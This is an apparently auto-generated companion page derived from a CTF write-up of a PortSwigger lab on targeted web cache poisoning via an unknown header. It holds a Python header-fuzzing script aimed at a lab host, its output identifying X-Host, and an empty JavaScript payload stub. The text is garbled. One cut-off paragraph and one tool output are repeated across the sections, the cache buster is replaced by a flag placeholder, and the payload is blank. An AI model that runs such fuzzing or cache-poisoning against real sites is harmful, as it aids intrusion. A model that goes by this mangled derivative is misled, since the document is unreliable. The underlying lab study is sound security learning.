# Targeted web cache poisoning using an unknown header

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-3C5DC5AC58E09EB9`
> Repository: siunam321/CTF-Writeups
> Original path: Portswigger-Labs/Web-Cache-Poisoning/Cache-4/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/Web-Cache-Poisoning/Cache-4/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Targeted web cache poisoning using an unknown header! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Concept

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Targeted web cache poisoning using an unknown header! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Targeted web cache poisoning using an unknown header and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Exploitation
- Exploitation (command 2)
- Exploitation (command 3)

## Tools

burpsuite, python, file

## Phases

### exploitation: Exploitation

Home page: Burp Suite HTTP history: In here, we see that the web application is using caches to cache the web content. Also, it has a HTTP header called Vary, and it specifies the User-Agent header. The Vary header specifies a list of additional headers that should be treated as part of the cache key even if they are normally unkeyed. It is commonly used to specify that the User-Agent header is keyed, for example, so that if the mobile version of a website is cached, this won't be served to non-

Documented artifact:

**Expected:** ┌[root♥siunam]-(~/ctf/Portswigger-Labs/Web-Cache-Poisoning)-[2023.01.23|20:57:16(HKT)]
└> python3 fuzz_header.py
[+] Found valid HTTP header: X-Host

### exploitation: Exploitation (command 2)

Home page: Burp Suite HTTP history: In here, we see that the web application is using caches to cache the web content. Also, it has a HTTP header called Vary, and it specifies the User-Agent header. The Vary header specifies a list of additional headers that should be treated as part of the cache key even if they are normally unkeyed. It is commonly used to specify that the User-Agent header is keyed, for example, so that if the mobile version of a website is cached, this won't be served to non-

```py
#!/usr/bin/env python3

import requests
from threading import Thread
from time import sleep

class Requester:
    def __init__(self, url, wordlistPath):
        self.__url = url
        self.__wordlistPath = wordlistPath

    def readFileAndSendRequest(self):
        counter = 0
        with open(self.__wordlistPath, 'r') as file:
            for header in file:
                # Prevent our fuzzing is being cached.
                # Otherwise it won't find the valid HTTP header
                cacheBuster = f'?buster=<REDACTED_FLAG>'

                thread = Thread(target=self.sendRequest, args=(header.strip(), cacheBuster))
                thread.start()
                sleep(0.02)
                counter += 1

    def sendRequest(self, cleanHeader, cacheBuster):
        payload = {cleanHeader: 'web-cache-poisoning-header-fuzzing.com'}
        finalURL = self.__url + cacheBuster

        requestResult = requests.get(finalURL, headers=payload)
        print(f'[*] Trying HTTP header: {cleanHeader:40s}', end='\r')

        if 'web-cache-poisoning-header-fuzzing.com' in requestResult.text:
            print(f'[+] Found valid HTTP header: {cleanHeader}')

def main():
    url = 'https://0a5500e503331cbbc06b90ea002f001a.web-security-academy.net/'
    wordlistPath = '/usr/share/seclists/Discovery/Web-Content/BurpSuite-ParamMiner/lowercase-headers'

    requester = Requester(url, wordlistPath)
    requester.readFileAndSendRequest()

if __name__ == '__main__':
    main()
```

**Expected:** ┌[root♥siunam]-(~/ctf/Portswigger-Labs/Web-Cache-Poisoning)-[2023.01.23|20:57:16(HKT)]
└> python3 fuzz_header.py
[+] Found valid HTTP header: X-Host

### exploitation: Exploitation (command 3)

Home page: Burp Suite HTTP history: In here, we see that the web application is using caches to cache the web content. Also, it has a HTTP header called Vary, and it specifies the User-Agent header. The Vary header specifies a list of additional headers that should be treated as part of the cache key even if they are normally unkeyed. It is commonly used to specify that the User-Agent header is keyed, for example, so that if the mobile version of a website is cached, this won't be served to non-

```js
document.write('');
```

**Expected:** ┌[root♥siunam]-(~/ctf/Portswigger-Labs/Web-Cache-Poisoning)-[2023.01.23|20:57:16(HKT)]
└> python3 fuzz_header.py
[+] Found valid HTTP header: X-Host

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Portswigger-Labs/Web-Cache-Poisoning/Cache-4/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/Web-Cache-Poisoning/Cache-4/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
